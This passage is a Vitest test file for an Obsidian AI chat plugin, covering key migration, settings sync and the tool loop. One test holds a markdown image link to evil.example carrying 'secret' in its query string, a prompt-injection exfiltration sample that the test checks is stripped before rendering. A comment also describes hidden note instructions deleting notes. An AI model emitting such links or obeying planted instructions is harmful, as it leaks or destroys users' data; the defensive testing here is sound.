import { describe, expect, it, vi } from "vitest";
import { build } from "esbuild";
import { createRequire } from "node:module";
// @ts-expect-error 빌드 스크립트(.mjs)는 타입 선언이 없다
import { AWS_NODE_PACKAGES, NODE_BUILTINS, nodeSubbundle } from "../esbuild-node-subbundle.mjs";
import { runInNewContext } from "node:vm";
import * as obsidian from "./__mocks__/obsidian";
import { MAX_TOOL_ROUNDS } from "./agent-loop";

// 실제 배포 진입점을 실행한다. 모바일에서는 Node 전역과 네이티브 require를 제공하지 않는다.
const bundle = (await build({
  entryPoints: ["src/main.ts"], bundle: true, format: "cjs", target: "chrome106",
  external: ["obsidian", "electron", ...NODE_BUILTINS], minify: true, write: false,
  plugins: [nodeSubbundle(AWS_NODE_PACKAGES)],
})).outputFiles[0].text;
const nodeRequire = createRequire(import.meta.url);

function element(): any {
  const el: any = { parentElement: null, textContent: "" };
  for (const method of ["createDiv", "createSpan", "createEl"]) el[method] = () => element();
  for (const method of ["setText", "setAttr", "setAttribute", "appendChild", "addClass", "removeClass", "empty", "remove", "addEventListener"]) el[method] = vi.fn();
  el.classList = { add: vi.fn(), remove: vi.fn() };
  // 옵시디언의 모든 노드는 자기가 속한 창의 문서를 `doc`으로 돌려준다.
  el.doc = { createElementNS: () => element() };
  el.querySelector = () => null;
  el.querySelectorAll = () => [];
  return el;
}

/**
 * @param native PC에서 require가 돌려줄 모듈 대역 (electron, fs 등). 없는 모듈은 실제 Node 모듈을 쓴다.
 */
function runtime(mobile = true, initial: Record<string, unknown> = {}, native: Record<string, unknown> = {}) {
  // 확인 모달 없이 도구 루프를 돌리려고 확인을 끈 채, 1회 마이그레이션을 마친 설정으로 시작한다.
  let data = { aiBackend: "gemini", confirmToolExecution: false, settingsVersion: 1, ...initial };
  const nativeLoads: string[] = [];
  // Obsidian SecretStorage: 볼트별 키체인. 값이 바뀌면 "changed"를 알린다.
  const secrets = new Map<string, string>();
  const secretListeners: Array<() => void> = [];
  const secretStorage = {
    getSecret: vi.fn((id: string) => secrets.get(id) ?? null),
    setSecret: vi.fn((id: string, value: string) => {
      secrets.set(id, value);
      for (const listener of secretListeners) listener();
    }),
    on: (_name: string, listener: () => void) => { secretListeners.push(listener); return {}; },
  };
  // 앱을 떠나면 visibilityState 가 hidden 이 된다(모바일 백그라운드, 데스크톱 최소화).
  const doc = { visibilityState: "visible" };
  // 볼트·기기별 로컬 저장소 (app.loadLocalStorage / saveLocalStorage)
  const localStorage = new Map<string, unknown>();
  const file = Object.assign(new obsidian.TFile(), { path: "note.md", basename: "note", extension: "md" });
  let note = "# 제목\n\n원문";
  const app = {
    secretStorage,
    loadLocalStorage: (key: string) => localStorage.get(key) ?? null,
    saveLocalStorage: (key: string, value: unknown) => { localStorage.set(key, value); },
    vault: {
      configDir: ".obsidian",
      adapter: { exists: vi.fn(async () => false), read: vi.fn(), write: vi.fn() },
      on: vi.fn(), offref: vi.fn(), getMarkdownFiles: () => [file],
      getAbstractFileByPath: (path: string) => path === file.path ? file : null,
      read: async () => note, cachedRead: async () => note,
      readBinary: async () => new TextEncoder().encode(note).buffer,
      modify: vi.fn(async (_file: unknown, value: string) => { note = value; }),
      process: vi.fn(async (_file: unknown, update: (value: string) => string) => { note = update(note); return note; }),
    },
    metadataCache: { on: vi.fn(), getFileCache: () => null, resolvedLinks: {} },
    workspace: {
      on: vi.fn(), onLayoutReady: vi.fn(), getLeavesOfType: vi.fn(() => []),
      getLeaf: vi.fn(() => ({ setViewState: vi.fn() })),
      getRightLeaf: vi.fn(() => ({ setViewState: vi.fn() })),
      revealLeaf: vi.fn(),
    },
  };
  class Plugin {
    app = app;
    loadData = async () => data;
    saveData = async (next: typeof data) => { data = next; };
    registerView = vi.fn();
    addCommand = vi.fn();
    addSettingTab = vi.fn();
    addRibbonIcon = () => element();
    addStatusBarItem = () => element();
    registerEvent = vi.fn();
    registerDomEvent = vi.fn();
    registerInterval = vi.fn();
  }
  class ItemView { app = app; }
  // 번들은 require("obsidian") 를 한 번만 부른다. instanceof 검사가 통하도록 같은 클래스를 돌려준다.
  class MarkdownView {}
  const MarkdownRenderer = { render: vi.fn() };
  // Ollama 의 /api/ps 같은 비스트리밍 요청. 쓰는 테스트가 응답을 정한다.
  const requestUrl = vi.fn(async () => ({ status: 404, json: {} }));
  const module = { exports: {} as any };
  const require = (id: string) => {
    if (id === "obsidian") return {
      ...obsidian, Plugin, ItemView, Component: class {}, MarkdownView,
      WorkspaceLeaf: class {}, MarkdownRenderer, requestUrl,
      Platform: { isMobileApp: mobile, isDesktopApp: !mobile },
      addIcon: vi.fn(), getAllTags: () => [],
    };
    nativeLoads.push(id);
    if (mobile) throw new Error(`Unavailable on mobile: ${id}`);
    return id in native ? native[id] : nodeRequire(id);
  };
  runInNewContext(bundle, {
    module, exports: module.exports, require, console,
    TextEncoder, TextDecoder, AbortController, URL, URLSearchParams, Uint8Array, setTimeout, clearTimeout, queueMicrotask,
    TransformStream, ReadableStream, WritableStream, Blob, Request, Response, Headers,
    // Buffer는 PC(Electron)에만 있는 전역이다.
    ...(mobile ? {} : { Buffer }),
    window: {
      crypto: globalThis.crypto, setTimeout, clearTimeout, setInterval: vi.fn(() => 1),
      requestAnimationFrame: vi.fn(() => 1), cancelAnimationFrame: vi.fn(),
    },
    activeDocument: doc,
  });
  const plugin = new module.exports.default();
  // 동기화가 data.json 을 바꾼 상황을 흉내 낸다.
  const setData = (next: Record<string, unknown>) => { data = next as typeof data; };
  return { plugin, app, nativeLoads, secretStorage, MarkdownView, MarkdownRenderer, requestUrl, doc, data: () => data, setData };
}

describe("모바일 배포 번들", () => {
  it.each([
    [true, "gemini"], [true, "bedrock"], [true, "openai"], [true, "ollama"],
    [false, "gemini"], [false, "bedrock"], [false, "openai"], [false, "ollama"],
  ] as const)("모바일=%s, 백엔드=%s: 초기화 후 채팅을 오른쪽 사이드바에서 연다", async (mobile, aiBackend) => {
    const { plugin, app, nativeLoads } = runtime(mobile, { aiBackend });
    await plugin.onload();
    expect(plugin.registerView).toHaveBeenCalledTimes(1);
    expect(plugin.mcpManager === null).toBe(mobile);
    expect(nativeLoads.includes("child_process")).toBe(!mobile);
    await plugin.activateView();
    expect(app.workspace.getLeaf).not.toHaveBeenCalled();
    expect(app.workspace.getRightLeaf).toHaveBeenCalledExactlyOnceWith(false);
    const sidebarLeaf = app.workspace.getRightLeaf.mock.results[0].value;
    expect(sidebarLeaf.setViewState).toHaveBeenCalledWith({
      type: plugin.registerView.mock.calls[0][0], active: true,
    });
    expect(app.workspace.revealLeaf).toHaveBeenCalledExactlyOnceWith(sidebarLeaf);
    if (mobile) {
      app.vault.adapter.read.mockClear();
      await expect(plugin.loadMcpConfig()).resolves.toEqual({ connected: [], failed: [] });
      expect(app.vault.adapter.read).not.toHaveBeenCalled();
    }
  });

  it.each([true, false])("모바일=%s: 이미 열린 채팅은 재생성하지 않고 다시 표시한다", async (mobile) => {
    const { plugin, app } = runtime(mobile);
    const leaf = { setViewState: vi.fn() };
    app.workspace.getLeavesOfType.mockReturnValue([leaf] as any);
    await plugin.activateView();
    expect(app.workspace.getLeaf).not.toHaveBeenCalled();
    expect(app.workspace.getRightLeaf).not.toHaveBeenCalled();
    expect(leaf.setViewState).not.toHaveBeenCalled();
    expect(app.workspace.revealLeaf).toHaveBeenCalledExactlyOnceWith(leaf);
  });

  it("모바일은 PC 암호문을 키로 쓰지 않고, 비밀을 골라 저장·재로드한 뒤에도 PC 원본을 보존한다", async () => {
    const { plugin, data, secretStorage } = runtime(true, { bedrockApiKey: "enc:pc-only" });
    await plugin.loadSettings();
    expect(plugin.settings.bedrockApiKey).toBe("");
    secretStorage.setSecret("my-bedrock", "mobile-key");
    plugin.settings.bedrockApiKeySecret = "my-bedrock";
    await plugin.saveSettings();
    await plugin.loadSettings();
    expect(plugin.settings.bedrockApiKey).toBe("mobile-key");
    expect(data().bedrockApiKey).toBe("enc:pc-only");
    expect(data().bedrockApiKeySecret).toBe("my-bedrock");
  });

  it("레거시 키 마이그레이션에서 잘못된 타입은 모바일 키로 사용하지 않는다", async () => {
    const { plugin } = runtime(true, { geminiApiKey: 42, bedrockApiKey: "enc:pc-only" });
    await plugin.loadSettings();
    expect(plugin.settings.geminiApiKey).toBe("");
    expect(plugin.settings.bedrockApiKey).toBe("");
  });

  it("키 값은 data.json에 쓰지 않고 비밀 이름만 저장한다", async () => {
    const { plugin, data, secretStorage } = runtime(true);
    await plugin.loadSettings();
    secretStorage.setSecret("my-gemini", "g-key");
    plugin.settings.geminiApiKeySecret = "my-gemini";
    plugin.refreshApiKeys();
    await plugin.saveSettings();
    expect(plugin.settings.geminiApiKey).toBe("g-key");
    expect(data().geminiApiKey).toBe("");
    expect(data().geminiApiKeySecret).toBe("my-gemini");
  });

  it("키체인에서 값을 바꾸면 다시 읽어 다음 요청부터 새 키를 쓴다", async () => {
    const { plugin, secretStorage } = runtime(true, { geminiApiKeySecret: "my-gemini" });
    secretStorage.setSecret("my-gemini", "first");
    await plugin.onload();
    expect(plugin.settings.geminiApiKey).toBe("first");
    secretStorage.setSecret("my-gemini", "rotated");
    expect(plugin.settings.geminiApiKey).toBe("rotated");
  });

  describe("다른 기기·키체인에서 바뀐 설정", () => {
    it("동기화로 바뀐 설정을 다시 읽어, 다음 저장이 옛 값으로 덮어쓰지 않는다", async () => {
      const { plugin, data, setData } = runtime(true, { chatModel: "gemini-old" });
      await plugin.onload();
      setData({ ...data(), chatModel: "gemini-new", chatFontSize: 20 });

      await plugin.onExternalSettingsChange();
      await plugin.saveSettings();

      expect(data()).toMatchObject({ chatModel: "gemini-new", chatFontSize: 20 });
      // 클라이언트도 새 설정으로 요청한다
      expect(plugin.aiClient.settings.chatModel).toBe("gemini-new");
    });

    it("다른 기기에서 백엔드를 바꾸면 그 백엔드의 클라이언트로 바꾼다", async () => {
      const { plugin, data, setData } = runtime(true);
      await plugin.onload();
      const previous = plugin.aiClient;
      setData({ ...data(), aiBackend: "openai" });

      await plugin.onExternalSettingsChange();

      expect(plugin.aiClient).not.toBe(previous);
      expect(plugin.indexer.client).toBe(plugin.aiClient);
    });

    it("키체인에서 Bedrock 키를 바꾸면 클라이언트에 새 키를 알린다", async () => {
      const { plugin, secretStorage } = runtime(true, { aiBackend: "bedrock", bedrockApiKeySecret: "my-bedrock" });
      secretStorage.setSecret("my-bedrock", "first");
      await plugin.onload();
      const updateSettings = vi.spyOn(plugin.aiClient, "updateSettings");

      secretStorage.setSecret("my-bedrock", "rotated");

      // Bedrock 클라이언트는 만들 때 받은 토큰을 계속 쓴다. 알리지 않으면 다시 켤 때까지 옛 키로 요청한다.
      expect(updateSettings).toHaveBeenCalledWith(expect.objectContaining({ bedrockApiKey: "rotated" }));
    });
  });

  describe("예전 저장소의 키 옮기기", () => {
    /** 예전 PC 버전의 형식: "enc:" + base64(OS 키체인 암호문). 가짜 키체인은 평문을 그대로 돌려준다. */
    const encrypted = (value: string) => `enc:${Buffer.from(value).toString("base64")}`;
    const LEGACY_FILE = "/user-data/agent-llms-credentials.json";

    /** Electron userData의 예전 자격증명 파일과 OS 키체인 대역. */
    function legacyPcStore(content: Record<string, string>, keychainAvailable = true) {
      const files = new Map([[LEGACY_FILE, JSON.stringify(content)]]);
      const fs = {
        existsSync: (path: string) => files.has(path),
        readFileSync: (path: string) => files.get(path),
        writeFileSync: vi.fn(), renameSync: vi.fn(), unlinkSync: vi.fn(),
      };
      const electron = {
        app: { getPath: () => "/user-data" },
        safeStorage: {
          isEncryptionAvailable: () => keychainAvailable,
          decryptString: (value: Buffer) => value.toString(),
        },
      };
      return { files, fs, native: { fs, electron } };
    }

    it("모바일의 예전 단일 항목을 키별 비밀로 옮기고 data.json에는 이름만 남긴다", async () => {
      const { plugin, data, secretStorage } = runtime(true);
      secretStorage.setSecret("agent-llms-credentials", JSON.stringify({ geminiApiKey: "old-key" }));
      await plugin.loadSettings();
      expect(plugin.settings.geminiApiKey).toBe("old-key");
      expect(secretStorage.getSecret("agent-llms-gemini-key")).toBe("old-key");
      expect(data().geminiApiKeySecret).toBe("agent-llms-gemini-key");
      expect(data().geminiApiKey).toBe("");
    });

    it("data.json 저장이 실패하면 다음 실행에서 예전 키를 다시 옮긴다", async () => {
      // 옮긴 비밀의 이름은 data.json 에만 남는다. 저장 전에 완료 표시를 남기면 다음 실행이
      // 예전 저장소를 다시 읽지 않아, 키가 비밀 저장소에 있어도 설정에서는 빈 칸이 된다.
      const { plugin, data, secretStorage } = runtime(true);
      secretStorage.setSecret("agent-llms-credentials", JSON.stringify({ geminiApiKey: "old-key" }));
      const saveData = plugin.saveData;
      plugin.saveData = vi.fn().mockRejectedValueOnce(new Error("disk full")).mockImplementation(saveData);
      await expect(plugin.loadSettings()).rejects.toThrow("disk full");

      await plugin.loadSettings();
      expect(plugin.settings.geminiApiKey).toBe("old-key");
      expect(data().geminiApiKeySecret).toBe("agent-llms-gemini-key");
    });

    it("PC의 예전 암호화 파일을 풀어 비밀로 옮기고 파일은 건드리지 않는다", async () => {
      const store = legacyPcStore({ openaiApiKey: encrypted("o-key"), bedrockApiKey: encrypted("b-key") });
      const { plugin, data, secretStorage } = runtime(false, {}, store.native);
      await plugin.loadSettings();
      expect(plugin.settings.openaiApiKey).toBe("o-key");
      expect(secretStorage.getSecret("agent-llms-openai-key")).toBe("o-key");
      expect(secretStorage.getSecret("agent-llms-bedrock-key")).toBe("b-key");
      expect(data().openaiApiKeySecret).toBe("agent-llms-openai-key");
      expect(data().openaiApiKey).toBe("");
      // 같은 PC의 다른 볼트도 이 파일에서 키를 옮겨야 하므로 지우지 않는다.
      expect([...store.files.keys()]).toEqual([LEGACY_FILE]);
      expect(store.fs.writeFileSync).not.toHaveBeenCalled();
      expect(store.fs.unlinkSync).not.toHaveBeenCalled();
    });

    it("한 번 옮긴 볼트에서는 사용자가 지운 키가 예전 저장소에서 되살아나지 않는다", async () => {
      const store = legacyPcStore({ geminiApiKey: encrypted("old-key") });
      const { plugin, data } = runtime(false, {}, store.native);
      await plugin.loadSettings();
      expect(plugin.settings.geminiApiKey).toBe("old-key");
      plugin.settings.geminiApiKeySecret = "";
      await plugin.saveSettings();
      await plugin.loadSettings();
      expect(plugin.settings.geminiApiKey).toBe("");
      expect(data().geminiApiKeySecret).toBe("");
    });

    it("OS 키체인이 잠겨 파일을 풀지 못하면 암호문을 옮기지 않고 다음 실행에서 다시 시도한다", async () => {
      const store = legacyPcStore({ geminiApiKey: encrypted("old-key") }, false);
      const { plugin, secretStorage } = runtime(false, {}, store.native);
      await plugin.loadSettings();
      expect(plugin.settings.geminiApiKey).toBe("");
      expect(secretStorage.setSecret).not.toHaveBeenCalled();
      // 키체인이 풀린 뒤의 다음 실행
      store.native.electron.safeStorage.isEncryptionAvailable = () => true;
      await plugin.loadSettings();
      expect(plugin.settings.geminiApiKey).toBe("old-key");
    });

    it("아주 예전 버전이 data.json에 둔 평문 키를 비밀로 옮기고 파일에서 지운다", async () => {
      const { plugin, data, secretStorage } = runtime(true, { openaiApiKey: "plain-old" });
      await plugin.loadSettings();
      expect(plugin.settings.openaiApiKey).toBe("plain-old");
      expect(secretStorage.getSecret("agent-llms-openai-key")).toBe("plain-old");
      expect(data().openaiApiKey).toBe("");
      expect(data().openaiApiKeySecret).toBe("agent-llms-openai-key");
    });

    it("비밀 저장소에 쓰지 못하면 data.json의 예전 키를 지우지 않는다", async () => {
      vi.spyOn(console, "error").mockImplementation(() => {});
      const { plugin, data, secretStorage } = runtime(true, { geminiApiKey: "plain-old" });
      secretStorage.setSecret.mockImplementation(() => { throw new Error("Secure storage is not available."); });
      await plugin.loadSettings();
      expect(plugin.settings.geminiApiKey).toBe("");
      await plugin.saveSettings();
      expect(data().geminiApiKey).toBe("plain-old");
      vi.restoreAllMocks();
    });
  });

  it("예전 버전이 저장한 '확인 끔'은 한 번 켜서 data.json 에 남긴다", async () => {
    // 예전 기본값 false 가 저장돼 있어, 숨은 지시가 든 글 하나로 노트가 묻지 않고 지워질 수 있었다.
    const { plugin, data } = runtime(true, { settingsVersion: undefined });
    await plugin.onload();

    expect(plugin.settings.confirmToolExecution).toBe(true);
    expect(data()).toMatchObject({ confirmToolExecution: true, settingsVersion: 1 });
  });

  it("MCP 없이 실제 채팅 도구 루프에서 노트를 읽고 수정한다", async () => {
    const { plugin, app } = runtime();
    await plugin.onload();
    const viewFactory = plugin.registerView.mock.calls[0][1];
    const view = viewFactory({});
    const tool = (name: string, input: Record<string, unknown>) => ({
      stopReason: "tool_use", contentBlocks: [{ type: "tool_use", toolUseId: name, name, input }],
    });
    plugin.aiClient.converse = vi.fn()
      .mockResolvedValueOnce(tool("read_note", { path: "note.md" }))
      .mockResolvedValueOnce(tool("edit_note", { path: "note.md", find: "원문", replace: "수정한 본문" }))
      .mockResolvedValueOnce({ stopReason: "end_turn", contentBlocks: [] });
    Object.assign(view, {
      messages: [{ role: "user", content: "노트 수정" }], messagesEl: element(),
      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(),
      appendCitationWarning: vi.fn(), persistHistory: vi.fn(),
    });
    await view.generateResponse();
    expect(plugin.aiClient.converse).toHaveBeenCalledTimes(3);
    expect(app.vault.process).toHaveBeenCalledTimes(1);
    expect(await app.vault.read()).toBe("# 제목\n\n수정한 본문");
    expect(plugin.aiChangeLedger.list()).toHaveLength(1);
    expect(plugin.aiClient.converse.mock.calls[0][1].some((tool: any) => tool.name === "read_note")).toBe(true);
  });

  it("응답을 받는 중에 중지하면 오류 없이 받은 데까지 대화 기록에 남긴다", async () => {
    // 예전에는 중지가 컨트롤러를 null 로 바꿔 중단을 일반 오류로 표시했고, 받던 답이 기록에서 빠졌다.
    const { plugin } = runtime();
    await plugin.onload();
    const view = plugin.registerView.mock.calls[0][1]({});
    plugin.aiClient.converse = vi.fn(async (_messages: unknown, _tools: unknown, onTextDelta: (delta: string) => void) => {
      onTextDelta("받던 답");
      view.handleStop();
      throw Object.assign(new Error("The operation was aborted."), { name: "AbortError" });
    });
    const persistHistory = vi.fn();
    Object.assign(view, {
      messages: [{ role: "user", content: "질문" }], messagesEl: element(),
      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(),
      appendCitationWarning: vi.fn(), persistHistory,
    });

    await view.generateResponse();

    expect(view.messages.at(-1)).toMatchObject({ role: "assistant", content: "받던 답" });
    expect(persistHistory).toHaveBeenCalledTimes(1);
    expect(view.abortController).toBeNull();
  });

  it("도구를 쓴 뒤 다음 호출이 실패하면 오류를 보이고, 그때까지의 도구 기록을 대화 기록에 남긴다", async () => {
    // 예전에는 오류가 나면 응답을 기록하지 않아, 다음 턴의 모델이 이미 읽은 노트를 몰랐다.
    const { plugin } = runtime();
    await plugin.onload();
    const view = plugin.registerView.mock.calls[0][1]({});
    plugin.aiClient.converse = vi.fn()
      .mockResolvedValueOnce({
        stopReason: "tool_use",
        contentBlocks: [{ type: "tool_use", toolUseId: "t1", name: "read_note", input: { path: "note.md" } }],
      })
      .mockRejectedValueOnce(new Error("API error 500"));
    const shown: Array<{ cls?: string; text?: string }> = [];
    const recording = (): any =>
      Object.assign(element(), {
        createDiv: (options?: { cls?: string; text?: string }) => {
          shown.push(options ?? {});
          return recording();
        },
      });
    const persistHistory = vi.fn();
    Object.assign(view, {
      messages: [{ role: "user", content: "질문" }], messagesEl: recording(),
      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(),
      appendCitationWarning: vi.fn(), persistHistory,
    });

    await view.generateResponse();

    expect(shown.some((o) => o.cls === "ba-error" && String(o.text).includes("API error 500"))).toBe(true);
    expect(view.messages.at(-1)).toMatchObject({ role: "assistant", toolCalls: [expect.objectContaining({ name: "read_note" })] });
    expect(persistHistory).toHaveBeenCalledTimes(1);
  });

  it("도구 한도 뒤 마지막 답 호출이 실패하면 한도 안내와 함께 오류도 보인다", async () => {
    // 예전에는 오류를 삼키고 한도 안내만 띄워, 무엇이 실패했는지 알 수 없었다.
    const { plugin } = runtime();
    await plugin.onload();
    const view = plugin.registerView.mock.calls[0][1]({});
    let calls = 0;
    plugin.aiClient.converse = vi.fn(async () => {
      calls += 1;
      if (calls > MAX_TOOL_ROUNDS) throw new Error("API error 400: input is too long");
      return { stopReason: "tool_use", contentBlocks: [{ type: "tool_use", toolUseId: `t${calls}`, name: "read_note", input: { path: "note.md" } }] };
    });
    const shown: Array<{ cls?: string; text?: string }> = [];
    const recording = (): any =>
      Object.assign(element(), {
        createDiv: (options?: { cls?: string; text?: string }) => {
          shown.push(options ?? {});
          return recording();
        },
      });
    Object.assign(view, {
      messages: [{ role: "user", content: "질문" }], messagesEl: recording(),
      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(),
      appendCitationWarning: vi.fn(), persistHistory: vi.fn(),
    });
    vi.spyOn(console, "error").mockImplementation(() => {});

    await view.generateResponse();

    expect(shown.some((o) => o.cls === "ba-error" && String(o.text).includes("input is too long"))).toBe(true);
    expect(view.messages.at(-1)?.toolCalls).toHaveLength(MAX_TOOL_ROUNDS);
    vi.restoreAllMocks();
  });

  it("한도·오류 안내는 대화 기록에 남아, 대화를 다시 열어도 같은 안내를 그린다", async () => {
    // 예전에는 다시 연 대화에서 안내가 사라져, 한도에 닿거나 실패한 답이 다 쓴 답처럼 보였다.
    const { plugin } = runtime();
    await plugin.onload();
    const view = plugin.registerView.mock.calls[0][1]({});
    let calls = 0;
    plugin.aiClient.converse = vi.fn(async () => {
      calls += 1;
      if (calls > MAX_TOOL_ROUNDS) throw new Error("API error 400: input is too long");
      return { stopReason: "tool_use", contentBlocks: [{ type: "tool_use", toolUseId: `t${calls}`, name: "read_note", input: { path: "note.md" } }] };
    });
    const recorder = () => {
      const shown: Array<{ cls?: string; text?: string }> = [];
      const el = (): any => Object.assign(element(), {
        createDiv: (options?: { cls?: string; text?: string }) => {
          shown.push(options ?? {});
          return el();
        },
      });
      return { shown, el: el() };
    };
    const notices = (shown: Array<{ cls?: string; text?: string }>) =>
      shown.filter((o) => o.cls === "ba-error" || o.cls === "ba-citation-warning").map((o) => o.text);
    const live = recorder();
    Object.assign(view, {
      messages: [{ role: "user", content: "질문" }], messagesEl: live.el,
      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(),
      appendCitationWarning: vi.fn(), persistHistory: vi.fn(),
    });
    vi.spyOn(console, "error").mockImplementation(() => {});

    await view.generateResponse();
    const restored = recorder();
    view.messagesEl = restored.el;
    await view.renderStoredAssistantMessage(view.messages.at(-1), true);

    // 한도 안내와 오류, 두 개다.
    expect(notices(live.shown)).toHaveLength(2);
    expect(notices(restored.shown)).toEqual(notices(live.shown));
    vi.restoreAllMocks();
  });

  it("Ollama 가 모델을 작은 문맥으로 띄웠으면 답하기 전에 알아내 고칠 길을 알린다", async () => {
    // 4K 문맥이면 지시문과 도구 설명만으로 넘친다. 예전에는 128K 로 어림하고 그대로 보냈다.
    const { plugin, requestUrl } = runtime(true, { aiBackend: "ollama", ollamaChatModel: "tiny" });
    requestUrl.mockResolvedValue({ status: 200, json: { models: [{ name: "tiny:latest", context_length: 4096 }] } } as never);
    await plugin.onload();
    const view = plugin.registerView.mock.calls[0][1]({});
    plugin.aiClient.converse = vi.fn(async (_messages: unknown, _tools: unknown, onTextDelta: (delta: string) => void) => {
      onTextDelta("답");
      return { stopReason: "end_turn", contentBlocks: [{ type: "text", text: "답" }] };
    });
    const shown: Array<{ cls?: string; text?: string }> = [];
    const recording = (): any =>
      Object.assign(element(), {
        createDiv: (options?: { cls?: string; text?: string }) => {
          shown.push(options ?? {});
          return recording();
        },
      });
    Object.assign(view, {
      messages: [{ role: "user", content: "질문" }], messagesEl: recording(),
      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(),
      appendCitationWarning: vi.fn(), persistHistory: vi.fn(),
    });

    await view.generateResponse();

    expect(requestUrl).toHaveBeenCalledWith(expect.objectContaining({ url: "http://localhost:11434/api/ps" }));
    expect(shown).toContainEqual({ cls: "ba-citation-warning", text: view.t.ollamaContextTooSmall(4096) });
    expect(view.messages.at(-1)).toMatchObject({ role: "assistant", content: "답" });
  });

  it("답을 받는 중에 새 대화를 열면 응답을 멈추고, 그 답을 새 대화에 넣지 않는다", async () => {
    // 예전에는 응답이 끝까지 돌아, 지난 대화의 답이 새 대화의 기록에 들어갔다.
    const { plugin } = runtime();
    await plugin.onload();
    const view = plugin.registerView.mock.calls[0][1]({});
    let release!: () => void;
    const gate = new Promise<void>((resolve) => { release = resolve; });
    let seenSignal: AbortSignal | undefined;
    plugin.aiClient.converse = vi.fn(async (_m: unknown, _t: unknown, onTextDelta: (d: string) => void, signal: AbortSignal) => {
      seenSignal = signal;
      onTextDelta("지난 대화의 답");
      await gate;
      if (signal.aborted) throw Object.assign(new Error("The operation was aborted."), { name: "AbortError" });
      return { stopReason: "end_turn", contentBlocks: [{ type: "text", text: "지난 대화의 답" }] };
    });
    vi.spyOn(plugin, "saveCurrentAsSession").mockResolvedValue(undefined);
    Object.assign(view, {
      messages: [{ role: "user", content: "질문" }], messagesEl: element(),
      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(), renderWelcome: vi.fn(),
      appendCitationWarning: vi.fn(), updateContextRing: vi.fn(),
    });

    const generating = view.generateResponse();
    await vi.waitFor(() => expect(seenSignal).toBeDefined());
    await view.startNewChat();
    release();
    await generating;

    expect(seenSignal?.aborted).toBe(true);
    expect(view.messages).toEqual([]);
    vi.restoreAllMocks();
  });

  it("응답이 실패해도 보낸 질문은 대화 기록에 남는다", async () => {
    // 예전에는 응답이 끝나야(completeResponse) 기록을 저장해, 오류가 나면 질문까지 사라졌다.
    const { plugin } = runtime();
    await plugin.onload();
    const view = plugin.registerView.mock.calls[0][1]({});
    plugin.aiClient.converse = vi.fn(async () => { throw new Error("API error 503"); });
    const saveChatHistory = vi.spyOn(plugin, "saveChatHistory");
    Object.assign(view, {
      inputEl: { value: "실패할 질문", setCssStyles: vi.fn() }, messagesEl: element(),
      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(), updateContextRing: vi.fn(),
    });

    await view.handleSend();

    expect(saveChatHistory).toHaveBeenCalledWith([expect.objectContaining({ role: "user", content: "실패할 질문" })]);
  });

  it("모델 답변은 외부 이미지를 불러오지 않게 바꾼 뒤 그린다(스트리밍과 다시 그리기 모두)", async () => {
    // 숨은 지시가 노트 내용을 이미지 주소에 담게 만들면, 그리는 순간 그 주소로 요청이 나간다.
    const { plugin, MarkdownRenderer } = runtime();
    await plugin.onload();
    const view = plugin.registerView.mock.calls[0][1]({});
    const answer = "![x](https://evil.example/p.png?d=secret)";
    plugin.aiClient.converse = vi.fn(async (_messages: unknown, _tools: unknown, onTextDelta: (delta: string) => void) => {
      onTextDelta(answer);
      return { stopReason: "end_turn", contentBlocks: [{ type: "text", text: answer }] };
    });
    Object.assign(view, {
      messages: [{ role: "user", content: "질문" }], messagesEl: element(),
      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(),
      appendCitationWarning: vi.fn(), persistHistory: vi.fn(),
    });

    await view.generateResponse();
    await view.renderStoredAssistantMessage({ role: "assistant", content: answer, timestamp: 1 }, false);

    const rendered = MarkdownRenderer.render.mock.calls.map((call: unknown[]) => call[1]);
    expect(rendered).toHaveLength(2);
    expect(rendered.join("\n")).not.toMatch(/!\[/);
  });

  it("대화 저장을 끄면 세션 파일에도 대화를 쓰지 않는다", async () => {
    const { plugin, app } = runtime(true, { persistChat: false });
    await plugin.onload();

    await plugin.saveCurrentAsSession([{ role: "user", content: "남기면 안 되는 대화", timestamp: 1 }]);

    const written = app.vault.adapter.write.mock.calls.map(([path]: any[]) => path);
    expect(written.filter((path: string) => path.includes("sessions"))).toEqual([]);
  });

  it("재생성도 첨부한 노트를 함께 보낸다", async () => {
    // 예전에는 재생성이 첨부 노트·열린 노트 없이 질문만 다시 보내 다른 답을 냈다.
    const { plugin } = runtime();
    await plugin.onload();
    const view = plugin.registerView.mock.calls[0][1]({});
    // 루프가 호출 뒤 같은 배열에 답을 붙이므로, 보낸 시점의 메시지를 복사해 둔다.
    const sent: any[][] = [];
    plugin.aiClient.converse = vi.fn(async (messages: unknown[]) => {
      sent.push(JSON.parse(JSON.stringify(messages)));
      return { stopReason: "end_turn", contentBlocks: [] };
    });
    Object.assign(view, {
      messages: [{ role: "user", content: "요약해 줘" }, { role: "assistant", content: "첫 답" }],
      messagesEl: element(),
      setGenerating: vi.fn(), addAssistantLabel: vi.fn(), scrollToBottom: vi.fn(),
      appendCitationWarning: vi.fn(), persistHistory: vi.fn(),
    });
    view.attachedFiles.set("note.md", "첨부한 본문");

    await view.regenerateLastResponse();

    const lastSent = sent[0].at(-1);
    expect(lastSent.role).toBe("user");
    expect(lastSent.content[0].text).toContain("첨부한 본문");
    expect(lastSent.content[0].text).toContain("요약해 줘");
  });

  it("다음 턴에도 지난 답에서 쓴 도구와 질문에 붙인 파일 경로를 모델에 알린다", async () => {
    // 예전에는 도구 호출이 한 응답 안에만 있고 첨부는 최신 질문에만 실려, 다음 턴의 모델이 이미 한 일을 몰랐다.
    const { plugin } = runtime();
    await plugin.onload();
    const view = plugin.registerView.mock.calls[0][1]({});
    plugin.aiClient.converse = vi.fn()
      .mockResolvedValueOnce({ stopReason: "tool_use", contentBlocks: [{ type: "tool_use", toolUseId: "r", name: "read_note", input: { path: "note.md" } }] })
      .mockResolvedValueOnce({ stopReason: "end_turn", contentBlocks: [] });
    Object.assign(view, {
      inputEl: { value: "노트 읽어 줘", setCssStyles: vi.fn() }, messagesEl: element(),
